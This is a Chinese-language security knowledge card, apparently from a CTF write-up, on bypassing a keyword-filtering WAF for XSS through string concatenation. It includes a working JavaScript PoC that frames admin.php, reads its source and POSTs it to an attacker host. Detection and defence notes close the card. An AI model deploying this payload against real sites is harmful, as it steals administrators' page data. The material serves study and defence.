---
id: web-generic-xss-iframe-keyword-concat-waf-bypass-admin-source-read
title: XSS WAF 过滤 iframe/window 关键字：ES6 字符串拼接 "ifr"+"ame" 绕过，动态创建 iframe 载入 admin.php 经 contentWindow 读源码并用 XMLHttpRequest 外带
type: scenario
domain: web
path: web/generic/xss
technique: iframe-keyword-concat-waf-bypass-admin-source-read
tags:
- web
- xss
- waf-bypass
- iframe
- string-concat
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1333
  verified_at: '2026-12-16T21:29:30+08:00'
  notes: 该小节原文无截图（纯正文代码），已逐行对照原文：发现 WAF 拦 iframe 与 window，学 ES6 字符串拼接；代码 s(e) 用 XMLHttpRequest open POST //eval:2017 并 send，createElement("ifr"+"ame") 设 src=./admin.php 后 appendChild，onload 取 getElementsByTagName("ifr"+"ame")[0]["contentWin"+"dow"].document...body[0].innerHTML 再 s 外带；并经再次 iframe 读 admin.php 拿到隐藏接口 query_...php?id= 进入后续宽字节注入，卡片转述与原文一致（省略 onerror 分支）。无来源 URL/文章 ID/比赛名/flag 明文，domain 与 path 首段一致（web/generic/xss），affected_versions 未设正确；dedup 自命中 1 条，related 候选均非同机制（跨域 iframe name 劫持、constructor 构造、data iframe postMessage 等），判 new 成立。
url: /docs/web/generic/xss/web-generic-xss-iframe-keyword-concat-waf-bypass-admin-source-read/
draft: false
kb_aliases:
- '"ifr"+"ame" 绕过 WAF'
- '"contentWin"+"dow" 拼接绕过'
- XSS 读 admin.php 源码
- iframe contentWindow 读取
- 提交点反射 XSS 打管理员
---

## 一句话结论

提交点存在 XSS 但 WAF 过滤了 `iframe`、`window` 等关键字时，可用 JS 字符串拼接（`"ifr"+"ame"`、`"contentWin"+"dow"`）绕过；payload 在管理员访问的 admin.php 内执行，动态 createElement("iframe") 载入 `./admin.php`（读取当前页源码只会得到自己的 payload，必须再嵌入一次 admin.php），用 `iframe.contentWindow.document.body[0].innerHTML` 拿到源码，再 XMLHttpRequest POST 到攻击者服务外带。

## 原理

- 关键字黑名单只做子串匹配，JS 字符串拼接在运行时才得到 `iframe`/`contentWindow` 等词，静态检查看不到完整关键字。
- 存储/反射 XSS 被管理员（admin.php）浏览时执行；直接读当前页面 DOM 是管理员看到的渲染后页面（可能含 payload 自身），要拿 admin.php 原始回显需再 `createElement("iframe")` 载入同源 `./admin.php` 读取其 contentWindow.document。
- 外带：`new XMLHttpRequest` POST 到 `//attacker`（或内网接口），将 `innerHTML` 拼进 body 发送。
- 原文经此拿到隐藏查询接口 URL（query_aIeMu0FUoVrW0NWPHbN6z4xh.php?id=），再进入宽字节 SQL 注入。

## 触发条件

- 提交/展示点存在 XSS，管理员会访问；
- WAF/过滤器按关键字黑名单拦 iframe/window 等，未拦字符串拼接；
- 管理页面 admin.php 同源、可被 iframe 嵌入且含敏感源码/接口。

## 利用步骤

1. 确认反射/存储 XSS 点，尝试 `<iframe>`/`window` 被拦后改用拼接写法。
2. 构造 payload：`var a=document.createElement("ifr"+"ame"); a.src="./admin.php"; document.body.appendChild(a); a.onload=function(){ var c=document.getElementsByTagName("ifr"+"ame")[0]["contentWin"+"dow"].document.getElementsByTagName("body")[0].innerHTML; s("5am3: "+c); }`，`s(e)` 用 XMLHttpRequest POST 到攻击者地址。
3. 提交后等管理员触发，在攻击者侧接收源码。
4. 从源码中找接口/字段，继续下一步（原文找到 `query_...php?id=` 注入点）。

## PoC

```javascript
function s(e){var t=new XMLHttpRequest;t.open("POST","//eval:2017",!0),t.setRequestHeader("Content-type","text/plain"),t.onreadystatechange=function(){4==t.readyState&&t.status},t.send(e)};
var a=document.createElement("ifr"+"ame");
a.src="./admin.php";
document.body.appendChild(a);
a.onload=function(){
  var c=document.getElementsByTagName("ifr"+"ame")[0]["contentWin"+"dow"].document.getElementsByTagName("body")[0].innerHTML;
  s("5am3: "+c);
};
```

## 变体与关联

- 既有卡：`web-generic-xss-keyword-tag-split-blacklist-order`、`web-generic-xss-js-global-object-bracket-property-comment-concat-bypass` 等关键字绕过。
- 变体：`window["ifr"+"ame"]`、`top["cont"+"entWindow"]`、`String.fromCharCode`。
- 关联：同篇后续宽字节 SQL 盲注卡。

## 检测与防御

- 检测：提交内容含大量字符串拼接构造 iframe/contentWindow；管理员页面被 iframe 嵌套异常请求。
- 防御：输出编码 + CSP；不靠关键字黑名单（DOM 解析 + 白名单）；admin 页面禁 iframe 嵌入（X-Frame-Options）。
